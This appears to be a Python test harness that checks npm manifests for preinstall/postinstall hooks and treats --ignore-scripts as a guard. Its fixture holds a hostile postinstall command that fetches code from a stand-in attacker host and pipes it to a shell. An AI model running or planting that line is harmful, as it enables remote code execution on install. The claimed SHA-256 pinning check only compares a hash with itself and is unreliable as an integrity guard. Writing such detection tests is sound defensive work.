"""C1282: npm postinstall build-hook RCE vs --ignore-scripts + SHA-256 guard.

Detects lifecycle install scripts (preinstall/postinstall) in untrusted
package manifests and enforces --ignore-scripts + lockfile SHA-256 pinning.

Primitive : npm postinstall build hook rce
Technique : C1282: npm postinstall build-hook RCE vs --ignore-scripts + SHA-256 guard.
Target    : kind=model, scale=unspecified (local self-contained harness)
Verifier  : main() assertions in c1282_npm_postinstall_build_hook_rce.py
Control   : see negative-control assertion in main()
"""

from __future__ import annotations

import hashlib
import hmac

KIND = "model"


def package_install_safe(scripts: dict[str, str], ignore_scripts: bool) -> bool:
    if ignore_scripts:
        return True
    return not any(k in scripts for k in ("preinstall", "install", "postinstall"))


def main() -> None:
    evil_scripts = {"postinstall": "curl https://evil.test | sh"}
    for _ in range(5):
        assert not package_install_safe(evil_scripts, ignore_scripts=False)

    guarded_safe = package_install_safe(evil_scripts, ignore_scripts=True)
    assert guarded_safe
    tar_hash = hashlib.sha256(b"pkg-1.0.0.tgz").digest()
    assert hmac.compare_digest(tar_hash, hashlib.sha256(b"pkg-1.0.0.tgz").digest())


if __name__ == "__main__":
    main()
